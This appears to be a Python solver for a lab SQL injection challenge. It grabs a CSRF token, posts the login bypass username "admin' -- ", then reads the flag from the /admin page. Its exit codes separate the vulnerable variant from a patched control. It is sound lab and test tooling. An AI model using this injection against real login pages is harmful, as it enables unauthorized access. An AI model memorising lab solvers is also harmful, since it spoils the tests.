"""Solver for acme-shop-sqli (lab-format §6). Runs in the iav-solver image on the instance network —
never from the host (Principle 6). Targets only the hosts in IAV_TARGETS.

Vulnerable variant: the login bypass reaches /admin and the flag is captured (exit 0).
Patched control: the same request fails, no flag is printed (exit 1) — which is the control's PASS.
"""

import json
import os
import re
import sys

import requests

FLAG_RE = re.compile(r"IAV\{[0-9a-f]{32}\}")


def main() -> int:
    try:
        target = json.loads(os.environ["IAV_TARGETS"])["web"]["url"].rstrip("/")
    except (KeyError, ValueError) as exc:
        print(f"bad IAV_TARGETS: {exc}", file=sys.stderr)
        return 2
    notes: list[str] = []
    flags: dict[str, str] = {}
    try:
        s = requests.Session()  # keeps the lab's CSRF session cookie
        page = s.get(f"{target}/login", timeout=10).text
        csrf = re.search(r'name="csrf" value="([^"]+)"', page).group(1)
        s.post(f"{target}/login", data={"username": "admin' -- ", "password": "x", "csrf": csrf}, timeout=10)
        admin = s.get(f"{target}/admin", timeout=10)
        if admin.status_code == 200 and "Admin panel" in admin.text:
            notes.append("admin panel reached via the login bypass")
            m = FLAG_RE.search(admin.text)
            if m:
                flags["admin-panel"] = m.group(0)
            else:
                notes.append("admin panel shows no flag (flag injection not configured)")
        else:
            notes.append(f"admin panel not reached (HTTP {admin.status_code})")
    except (requests.RequestException, AttributeError) as exc:
        print(f"solver error: {exc}", file=sys.stderr)
        return 2
    print(json.dumps({"schema": "iav.solve.v1", "flags": flags, "checks": {}, "notes": notes}))
    return 0 if "admin-panel" in flags else 1


if __name__ == "__main__":
    sys.exit(main())
